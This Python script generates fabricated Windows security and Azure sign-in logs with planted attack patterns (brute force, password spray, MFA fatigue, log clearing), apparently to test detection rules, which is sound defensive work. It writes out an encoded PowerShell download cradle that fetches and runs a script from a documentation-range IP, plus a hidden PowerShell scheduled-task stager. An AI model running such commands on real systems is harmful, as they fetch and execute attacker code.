#!/usr/bin/env python3
"""Generate synthetic SecurityEvent and SigninLogs sample data.

Everything here is fabricated. IP addresses come from the RFC 5737
documentation ranges (203.0.113.0/24, 198.51.100.0/24, 192.0.2.0/24) and
RFC 1918 space; users live in example.com. The generator is deterministic
(seeded) so the planted attacks below land in the same place every run:

SecurityEvent.json
  * brute force      203.0.113.45 -> SRV-FILE01, 30 x 4625 then 1 x 4624
  * NTLM spray       workstation KALI-BOX fails 4776 for 15 accounts
  * log cleared      1102 on SRV-WEB01 by adm-mallory
  * account created  4720 svc_backup2 on SRV-WEB01 by adm-mallory
  * audit policy     4719 with %%8448 (success auditing removed)
  * encoded PS       4688 powershell -nop -w hidden -enc ... on WS-ACCT07
  * 4648 fan-out     adm-mallory from WS-ACCT07 to 6 servers

SigninLogs.json
  * password spray   198.51.100.77 fails 50126 against 15 users
  * legacy auth      IMAP4 success for pwilson from 198.51.100.23
  * MFA fatigue      12 x 500121 to ljones from 203.0.113.99
  * high risk        successful sign-in flagged RiskLevelDuringSignIn=high

Usage:
    python scripts/generate_sample_data.py --out samples [--seed 7]
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

BASE_TIME = datetime(2026, 3, 14, 8, 0, 0, tzinfo=timezone.utc)
DOMAIN = "CORP"
UPN_SUFFIX = "example.com"

USERS = ["jdoe", "bsmith", "ljones", "pwilson", "mchen", "rgarcia", "akhan", "tnguyen",
         "sokafor", "dmiller", "evance", "hpatel", "kreyes", "olarsen", "ysato", "cbaker"]
HOSTS = ["SRV-FILE01", "SRV-WEB01", "SRV-SQL02", "DC01", "WS-ACCT07", "WS-ENG12", "WS-HR03"]
INTERNAL_IPS = ["10.10.1.21", "10.10.1.22", "10.10.2.45", "10.10.2.46", "10.10.3.7", "10.10.3.8"]

LOCATIONS = {
    "US-NYC": {"city": "New York", "state": "New York", "countryOrRegion": "US",
               "geoCoordinates": {"latitude": 40.7128, "longitude": -74.0060}},
    "US-CHI": {"city": "Chicago", "state": "Illinois", "countryOrRegion": "US",
               "geoCoordinates": {"latitude": 41.8781, "longitude": -87.6298}},
    "GB-LON": {"city": "London", "state": "England", "countryOrRegion": "GB",
               "geoCoordinates": {"latitude": 51.5074, "longitude": -0.1278}},
    "NG-LOS": {"city": "Lagos", "state": "Lagos", "countryOrRegion": "NG",
               "geoCoordinates": {"latitude": 6.5244, "longitude": 3.3792}},
}


def ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def security_event(time: datetime, event_id: int, computer: str, **fields: Any) -> dict[str, Any]:
    """Build a SecurityEvent row with the columns the rules rely on."""
    row: dict[str, Any] = {
        "TimeGenerated": ts(time),
        "Computer": f"{computer}.corp.example.com",
        "EventID": event_id,
        "Channel": "Security",
        "EventSourceName": "Microsoft-Windows-Security-Auditing",
        "Activity": ACTIVITY.get(event_id, f"{event_id} - event"),
        "AccountType": "User",
    }
    row.update(fields)
    return row


ACTIVITY = {
    4624: "4624 - An account was successfully logged on.",
    4625: "4625 - An account failed to log on.",
    4648: "4648 - A logon was attempted using explicit credentials.",
    4688: "4688 - A new process has been created.",
    4719: "4719 - System audit policy was changed.",
    4720: "4720 - A user account was created.",
    4776: "4776 - The computer attempted to validate the credentials for an account.",
    1102: "1102 - The audit log was cleared.",
}


def gen_security_events(rng: random.Random) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    t0 = BASE_TIME

    # Background: successful logons through the day, a few isolated failures.
    for minute in range(0, 8 * 60, 7):
        user = rng.choice(USERS)
        host = rng.choice(HOSTS)
        rows.append(security_event(
            t0 + timedelta(minutes=minute), 4624, host,
            TargetUserName=user, TargetDomainName=DOMAIN, SubjectUserName=f"{host}$",
            LogonType=rng.choice([2, 3, 10]), IpAddress=rng.choice(INTERNAL_IPS),
            LogonProcessName="NtLmSsp", AuthenticationPackageName="NTLM", KeyLength=128,
        ))
        if rng.random() < 0.12:
            rows.append(security_event(
                t0 + timedelta(minutes=minute, seconds=30), 4625, host,
                TargetUserName=user, TargetDomainName=DOMAIN, SubjectUserName="-",
                LogonType=rng.choice([2, 3]), IpAddress=rng.choice(INTERNAL_IPS),
                Status="0xC000006D", SubStatus="0xC000006A", FailureReason="%%2313",
            ))

    # Background 4776 successes and a couple of typos.
    for minute in range(0, 8 * 60, 11):
        rows.append(security_event(
            t0 + timedelta(minutes=minute), 4776, "DC01",
            TargetUserName=rng.choice(USERS), Workstation=rng.choice(["WS-ENG12", "WS-HR03"]),
            Status="0x0", PackageName="MICROSOFT_AUTHENTICATION_PACKAGE_V1_0",
        ))

    # Benign 4688 PowerShell (should NOT fire the encoded-PowerShell rule).
    rows.append(security_event(
        t0 + timedelta(hours=2), 4688, "SRV-SQL02",
        SubjectUserName="svc-backup", SubjectDomainName=DOMAIN, Process="powershell.exe",
        NewProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", NewProcessId="0x1a2c",
        CommandLine="powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\nightly-backup.ps1",
        ParentProcessName="C:\\Windows\\System32\\svchost.exe", TokenElevationType="%%1936",
    ))
    # SCCM-launched encoded command (excluded by parent process).
    rows.append(security_event(
        t0 + timedelta(hours=2, minutes=5), 4688, "WS-ENG12",
        SubjectUserName="SYSTEM", SubjectDomainName="NT AUTHORITY", Process="powershell.exe",
        NewProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", NewProcessId="0x2b10",
        CommandLine="powershell.exe -NonInteractive -EncodedCommand " + base64.b64encode(
            "Get-CimInstance Win32_OperatingSystem".encode("utf-16-le")).decode(),
        ParentProcessName="C:\\Windows\\CCM\\CcmExec.exe", TokenElevationType="%%1936",
    ))

    # --- Planted attack chain ------------------------------------------------
    attacker_ip = "203.0.113.45"
    bf_start = t0 + timedelta(hours=3, minutes=10)
    targets = ["administrator", "jdoe", "bsmith", "backup", "admin"]
    for i in range(30):
        rows.append(security_event(
            bf_start + timedelta(seconds=i * 20), 4625, "SRV-FILE01",
            TargetUserName=targets[i % len(targets)], TargetDomainName=DOMAIN, SubjectUserName="-",
            LogonType=3, IpAddress=attacker_ip, WorkstationName="KALI-BOX",
            Status="0xC000006D", SubStatus="0xC000006A", FailureReason="%%2313",
        ))
    rows.append(security_event(
        bf_start + timedelta(minutes=12), 4624, "SRV-FILE01",
        TargetUserName="jdoe", TargetDomainName=DOMAIN, SubjectUserName="-",
        LogonType=3, IpAddress=attacker_ip, WorkstationName="KALI-BOX",
        LogonProcessName="NtLmSsp", AuthenticationPackageName="NTLM", KeyLength=128,
    ))

    # NTLM spray against the DC from the same box: 15 accounts, one try each.
    spray_start = t0 + timedelta(hours=3, minutes=30)
    for i, user in enumerate(USERS[:15]):
        rows.append(security_event(
            spray_start + timedelta(seconds=i * 5), 4776, "DC01",
            TargetUserName=user, Workstation="KALI-BOX", Status="0xC000006A",
            PackageName="MICROSOFT_AUTHENTICATION_PACKAGE_V1_0",
        ))

    # Post-compromise on SRV-WEB01 by a stolen admin account.
    web_t = t0 + timedelta(hours=4)
    rows.append(security_event(
        web_t, 4720, "SRV-WEB01",
        SubjectUserName="adm-mallory", SubjectDomainName=DOMAIN, SubjectLogonId="0x3e7a1",
        TargetUserName="svc_backup2", TargetDomainName="SRV-WEB01", TargetSid="S-1-5-21-1004336348-1177238915-682003330-1104",
    ))
    rows.append(security_event(
        web_t + timedelta(minutes=2), 4719, "SRV-WEB01",
        SubjectUserName="adm-mallory", SubjectDomainName=DOMAIN, SubjectLogonId="0x3e7a1",
        CategoryId="%%8274", SubcategoryGuid="{0CCE922B-69AE-11D9-BED3-505054503030}",
        AuditPolicyChanges="%%8448, %%8450",
    ))
    rows.append(security_event(
        web_t + timedelta(minutes=3), 1102, "SRV-WEB01",
        SubjectUserName="adm-mallory", SubjectDomainName=DOMAIN, SubjectLogonId="0x3e7a1",
        SubjectUserSid="S-1-5-21-1004336348-1177238915-682003330-1105",
    ))

    # New account dropped straight into local Administrators (4732); a benign
    # add to a non-privileged group is included as a negative case.
    rows.append(security_event(
        web_t + timedelta(minutes=1), 4732, "SRV-WEB01",
        SubjectUserName="adm-mallory", SubjectDomainName=DOMAIN, SubjectLogonId="0x3e7a1",
        TargetUserName="Administrators", TargetDomainName="Builtin", TargetSid="S-1-5-32-544",
        MemberName="CN=svc_backup2,CN=Users,DC=corp,DC=example,DC=com",
        MemberSid="S-1-5-21-1004336348-1177238915-682003330-1104",
        Activity="4732 - A member was added to a security-enabled local group.",
    ))
    rows.append(security_event(
        t0 + timedelta(hours=1, minutes=15), 4732, "SRV-FILE01",
        SubjectUserName="adm-helpdesk", SubjectDomainName=DOMAIN, SubjectLogonId="0x2c1f0",
        TargetUserName="Finance-Share-RO", TargetDomainName=DOMAIN, TargetSid="S-1-5-21-1004336348-1177238915-682003330-2201",
        MemberName="CN=cbaker,CN=Users,DC=corp,DC=example,DC=com",
        MemberSid="S-1-5-21-1004336348-1177238915-682003330-1340",
        Activity="4732 - A member was added to a security-enabled local group.",
    ))
    # Persistence via scheduled task running a PowerShell stager (4698).
    task_xml = (
        "<?xml version=\"1.0\" encoding=\"UTF-16\"?><Task version=\"1.2\">"
        "<Principals><Principal id=\"Author\"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>"
        "<Actions Context=\"Author\"><Exec><Command>C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Command>"
        "<Arguments>-nop -w hidden -File C:\\Users\\Public\\update.ps1</Arguments></Exec></Actions></Task>"
    )
    rows.append(security_event(
        web_t + timedelta(minutes=4), 4698, "SRV-WEB01",
        SubjectUserName="adm-mallory", SubjectDomainName=DOMAIN, SubjectLogonId="0x3e7a1",
        TaskName="\\WindowsUpdateCheck", TaskContent=task_xml,
        Activity="4698 - A scheduled task was created.",
    ))

    # Encoded PowerShell download cradle on a workstation.
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/stage.ps1')"
    encoded = base64.b64encode(payload.encode("utf-16-le")).decode()
    rows.append(security_event(
        t0 + timedelta(hours=4, minutes=20), 4688, "WS-ACCT07",
        SubjectUserName="bsmith", SubjectDomainName=DOMAIN, Process="powershell.exe",
        NewProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", NewProcessId="0x1f44",
        CommandLine=f"powershell.exe -nop -w hidden -enc {encoded}",
        ParentProcessName="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        TokenElevationType="%%1938",
    ))

    # Explicit-credential fan-out from the workstation to six servers.
    fan_t = t0 + timedelta(hours=4, minutes=30)
    for i, server in enumerate(["SRV-FILE01", "SRV-SQL02", "DC01", "SRV-WEB01", "SRV-APP03", "SRV-PRINT01"]):
        rows.append(security_event(
            fan_t + timedelta(seconds=i * 40), 4648, "WS-ACCT07",
            SubjectUserName="bsmith", SubjectDomainName=DOMAIN, SubjectLogonId="0x5a2c3",
            TargetUserName="adm-mallory", TargetDomainName=DOMAIN,
            TargetServerName=f"{server}.corp.example.com", TargetInfo=f"{server}.corp.example.com",
            ProcessName="C:\\Windows\\System32\\wsmprovhost.exe", IpAddress="10.10.3.7",
        ))

    rows.sort(key=lambda r: r["TimeGenerated"])
    return rows


def signin(time: datetime, user: str, ip: str, result: str, loc: str, **fields: Any) -> dict[str, Any]:
    row: dict[str, Any] = {
        "TimeGenerated": ts(time),
        "UserPrincipalName": f"{user}@{UPN_SUFFIX}",
        "UserDisplayName": user.title(),
        "UserId": f"00000000-0000-4000-8000-{int(hashlib.sha1(user.encode()).hexdigest()[:12], 16) % 10**12:012d}",
        "IPAddress": ip,
        "ResultType": result,
        "ResultDescription": "" if result == "0" else RESULT_TEXT.get(result, "Failure"),
        "AppDisplayName": "Office 365 Exchange Online",
        "ClientAppUsed": "Browser",
        "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/124.0",
        "Location": LOCATIONS[loc]["countryOrRegion"],
        "LocationDetails": LOCATIONS[loc],
        "Status": {"errorCode": int(result), "additionalDetails": "" if result == "0" else RESULT_TEXT.get(result, "")},
        "RiskLevelDuringSignIn": "none",
        "RiskLevelAggregated": "none",
        "RiskState": "none",
        "RiskDetail": "none",
        "RiskEventTypes_V2": [],
        "ConditionalAccessStatus": "success",
        "AuthenticationRequirement": "multiFactorAuthentication",
    }
    row.update(fields)
    return row


RESULT_TEXT = {
    "50126": "Error validating credentials due to invalid username or password.",
    "50053": "Account is locked because user tried to sign in too many times with an incorrect user ID or password.",
    "500121": "MFA denied; user declined the authentication",
    "50074": "Strong Authentication is required.",
}


def gen_signin_logs(rng: random.Random) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    t0 = BASE_TIME
    office_ips = ["203.0.113.10", "203.0.113.11"]

    # Background: office sign-ins, mostly NYC with some Chicago.
    for minute in range(0, 8 * 60, 9):
        user = rng.choice(USERS)
        rows.append(signin(t0 + timedelta(minutes=minute), user, rng.choice(office_ips), "0",
                           rng.choice(["US-NYC", "US-NYC", "US-CHI"])))
        if rng.random() < 0.08:
            rows.append(signin(t0 + timedelta(minutes=minute, seconds=20), user, rng.choice(office_ips),
                               "50126", "US-NYC"))

    # Password spray from a single external IP: 15 users, one failure each.
    spray_ip = "198.51.100.77"
    spray_t = t0 + timedelta(hours=2, minutes=15)
    for i, user in enumerate(USERS[:15]):
        rows.append(signin(spray_t + timedelta(seconds=i * 12), user, spray_ip, "50126", "NG-LOS",
                           ClientAppUsed="Other clients", AppDisplayName="Office 365 Exchange Online",
                           UserAgent="BAV2ROPC", AuthenticationRequirement="singleFactorAuthentication"))

    # Legacy auth success (IMAP4) - the credential that the spray found.
    rows.append(signin(t0 + timedelta(hours=2, minutes=40), "pwilson", "198.51.100.23", "0", "NG-LOS",
                       ClientAppUsed="IMAP4", UserAgent="BAV2ROPC",
                       AuthenticationRequirement="singleFactorAuthentication"))

    # MFA fatigue: 12 prompts to ljones in 20 minutes, mostly declined.
    fatigue_ip = "203.0.113.99"
    fatigue_t = t0 + timedelta(hours=5)
    for i in range(12):
        detail = "MFA denied; user declined the authentication" if i % 3 else \
                 "MFA denied; user did not respond to mobile app notification"
        rows.append(signin(fatigue_t + timedelta(seconds=i * 95), "ljones", fatigue_ip, "500121", "GB-LON",
                           Status={"errorCode": 500121, "additionalDetails": detail}))
    # ... and the approval that finally went through, flagged high risk.
    rows.append(signin(fatigue_t + timedelta(minutes=21), "ljones", fatigue_ip, "0", "GB-LON",
                       RiskLevelDuringSignIn="high", RiskLevelAggregated="high", RiskState="atRisk",
                       RiskDetail="none", RiskEventTypes_V2=["unfamiliarFeatures", "anonymizedIPAddress"],
                       ConditionalAccessStatus="notApplied"))
    # Impossible travel pair for ljones: NYC at 08:30 and London at 09:10.
    rows.append(signin(t0 + timedelta(minutes=30), "ljones", "203.0.113.10", "0", "US-NYC"))

    rows.sort(key=lambda r: r["TimeGenerated"])
    return rows


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--out", type=Path, default=Path("samples"))
    parser.add_argument("--seed", type=int, default=7)
    args = parser.parse_args(argv)

    rng = random.Random(args.seed)
    args.out.mkdir(parents=True, exist_ok=True)
    sec = gen_security_events(rng)
    sig = gen_signin_logs(rng)
    (args.out / "SecurityEvent.json").write_text(json.dumps(sec, indent=1), encoding="utf-8")
    (args.out / "SigninLogs.json").write_text(json.dumps(sig, indent=1), encoding="utf-8")
    print(f"wrote {len(sec)} SecurityEvent rows -> {args.out / 'SecurityEvent.json'}")
    print(f"wrote {len(sig)} SigninLogs rows -> {args.out / 'SigninLogs.json'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
